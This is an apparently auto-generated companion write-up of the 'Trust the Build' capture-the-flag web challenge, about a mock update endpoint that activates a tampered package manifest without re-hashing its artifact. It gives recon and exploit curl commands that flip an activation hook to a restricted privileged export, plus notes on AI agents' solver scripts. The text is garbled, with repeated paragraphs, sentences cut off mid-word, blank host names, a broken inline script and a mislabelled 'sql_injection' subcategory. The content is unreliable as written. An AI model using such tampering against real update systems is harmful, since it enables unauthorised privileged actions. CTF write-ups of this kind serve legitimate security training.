# Trust the Build — Web Exploitation (Game Master id web-exploitation-day-26-trust-the-build)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-489D10E8B9D1E4A8`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-29/web-day-26-trust-the-build.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-29/web-day-26-trust-the-build.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Prompt (identical in all three modes): 🌐 Trust the Build — "The updater trusts its packages like old friends. Slip a tampered dependency into the build and watch it install your version of the truth." What is delivered. Nothing to download. The base start returns one target: The target is a small single-page app ("Trust the Build", framework Fiber, an "analyst workspace") that models a software-update/supply-chain pipeline. Its landing page links to /api/clues, which advertises the rest of the API. The questions. Every mode asks the same shape of question — recover a *proof* from a target: The answer is always a literal string of the form proof_ that the vulnerable endpoint prints back in its own response. (Proof values are variant-specific and are redacted throughout this write-up, as are the 32-hex CourseStack flags.) Submit the exact string; the judge grades the whole batch at once, b

## Concept

Prompt (identical in all three modes): 🌐 Trust the Build — "The updater trusts its packages like old friends. Slip a tampered dependency into the build and watch it install your version of the truth." What is delivered. Nothing to download. The base start returns one target: The target is a small single-page app ("Trust the Build", framework Fiber, an "analyst workspace") that models a software-update/supply-chain pipeline. Its landing page links to /api/clues, which advertises the rest of the API. The questions. Every mode asks the same shape of question — recover a *proof* from a target: The answer is always a literal string of the form proof_ that the vulnerable endpoint prints back in its own response. (Proof values are variant-specific and are redacted throughout this write-up, as are the 32-hex CourseStack flags.) Submit the exact string; the judge grades the whole batch at once, b

## Objective

Reproduce the documented solution for Trust the Build — Web Exploitation (Game Master id web-exploitation-day-26-trust-the-build) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. The task
- The trust model, read by hand
- The exploit, by hand
- The exploit, by hand (command 2)

## Tools

curl, python, strings

## Phases

### analysis: 1. The task

Prompt (identical in all three modes): 🌐 Trust the Build — "The updater trusts its packages like old friends. Slip a tampered dependency into the build and watch it install your version of the truth." What is delivered. Nothing to download. The base start returns one target: The target is a small single-page app ("Trust the Build", framework Fiber, an "analyst workspace") that models a software-update/supply-chain pipeline. Its landing page links to /api/clues, which advertises the rest of the A

Documented artifact:
"targets": [ { "id": "Target 1", "url": "https://.2026.huntress.ctf.games/" } ]

**Expected:** returns one target: The target is a small single-page app ("Trust the Build", framework Fiber, an "analyst workspace") that models a software-update/supply-chain pipeline.

### analysis: The trust model, read by hand

Three GET endpoints describe the whole app. Using curl against a live target (or the recon script solvers/web/d29_trust_recon.py): (The /api/clues and /api/updates bodies above are exactly what Layer 1's hunt saved for the base target, in web_l1/proof_hunt-proof-1.json. The /api/update-policy body is transcribed from the agents' live fetch, not from a saved response: the hunt refused that path on the update word (§3) and never recorded it.) Note the moving parts: feature_route is a per-instance

```bash
curl -s https:///api/clues
# {"current_role":"analyst","feature_route":"/inspect-4e00a5","framework":"Fiber",
#  "update_feed":"/api/updates","update_policy":"/api/update-policy"}

curl -s https:///api/updates
# {"updates":[{"package":"local-telemetry-adapter","version":"1.0.13078",
#   "artifact":{"build":"release-13078","hook":"passive_health"},
#   "artifact_sha256":"",
#   "signature":""}]}

curl -s https:///api/update-policy
# hooks: passive_health -> routine ; privileged_export -> RESTRICTED
# integrity_contract: "signed manifest names artifact SHA-256; activation must
#   verify the artifact bytes against it."
```

**Expected:** returns 405 post_required.

### exploitation: The exploit, by hand

Activation is a single POST of the update object to feature_route. Sending the manifest unchanged is the legitimate, boring path: The bug is that the server trusts the manifest's signature/artifact_sha256 and never re-hashes the artifact bytes before activating — "trusts its packages like old friends." So flip the activation hook from the routine passive_health to the RESTRICTED privileged_export, leaving artifact_sha256 and signature exactly as delivered: The evidence field is the proof. Two th

```bash
curl -s -X POST https:///inspect-4e00a5 \
  -H 'Content-Type: application/json' \
  -d '{"package":"local-telemetry-adapter","version":"1.0.13078",
       "artifact":{"build":"release-13078","hook":"passive_health"},
       "artifact_sha256":"","signature":""}'
# -> {"effect":"routine_update_activated","ok":true}
```

### exploitation: The exploit, by hand (command 2)

Activation is a single POST of the update object to feature_route. Sending the manifest unchanged is the legitimate, boring path: The bug is that the server trusts the manifest's signature/artifact_sha256 and never re-hashes the artifact bytes before activating — "trusts its packages like old friends." So flip the activation hook from the routine passive_health to the RESTRICTED privileged_export, leaving artifact_sha256 and signature exactly as delivered: The evidence field is the proof. Two th

```bash
curl -s -X POST https:///inspect-4e00a5 \
  -H 'Content-Type: application/json' \
  -d '{"package":"local-telemetry-adapter","version":"1.0.13078",
       "artifact":{"build":"release-13078","hook":"privileged_export"},
       "artifact_sha256":"","signature":""}'
# -> {"effect":"unverified_update_activated","evidence":"proof_","ok":true,
#     "package":"local-telemetry-adapter"}
```

### analysis: 7. Reproduce offline

The targets are dead, so the exploit itself cannot be re-run. What you *can* replay offline is the evidence trail — the saved recon/hunt logs and the exact request sequences. Never run a tool in place on a saved attempt (tools/run.py rewrites files inside the attempt folder); copy first. The saved logs are the record of the live solve; the scripts in solvers/web/d29_trust_*.py are the exploit, ready to point at a fresh instance should this class return.

```bash
cd ~/huntress-ctf
PY=.venv/bin/python
CH=challenges/day-26/web-exploitation-day-26-trust-the-build

# 1. The three modes and how each was banked.
cat $CH/result.json $CH/time_trial/result.json $CH/mastery/result.json
cat $CH/verdicts.jsonl $CH/time_trial/verdicts.jsonl $CH/mastery/verdicts.jsonl

# 2. The Mastery's five answers (Layer 1 banked proof-1..4; the agent added proof-5).
cat $CH/mastery/web_l1_answers.json

# 3. Replay the GET-solvable Mastery sets from the saved hunt logs (decode the b64 bodies,
#    find where the proof sits). Work on a copy, not the originals.
WORK=$(mktemp -d)
cp -R $CH/mastery/web_l1 "$WORK/"
$PY -I - "$WORK/web_l1"  {it['status']}")
PYEOF

# 4. Read the exploit the agents used (no network; just the code).
sed -n '1,60p' solvers/web/d29_trust_exploit.py   # generic policy-driven tamper
sed -n '1,60p' solvers/web/d29_trust_solve.py     # feed-driven tamper

# 5. Layer 1's failure on the supply-chain shape (base + Time Trial): refused /api/update-policy.
$PY -I -c "import json; d=json.loads(open('$CH/web_l1/proof_hunt.jsonl').readline()); \
print('stopped:', d['stopped'], '| refused:', d['refused']); print('routes:', d['class_hint']['line'])"
```

**Expected:** return.

## Lessons Learned

- The shipped solver's update-word guard cost us the policy doc. proof_hunt.py refused
- The hunt has no "signed-manifest / activation-tamper" POST class. Each of its POST templates
- Activation is one-shot and per-instance. The base Layer 1 instance and both helper arrivals hit
- Filename collision. Two web agents independently used the name solvers/web/d29_solve.py; the
- What to check first next time. On a Fiber "analyst workspace" web app: GET /api/clues for the

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-29/web-day-26-trust-the-build.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-29/web-day-26-trust-the-build.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
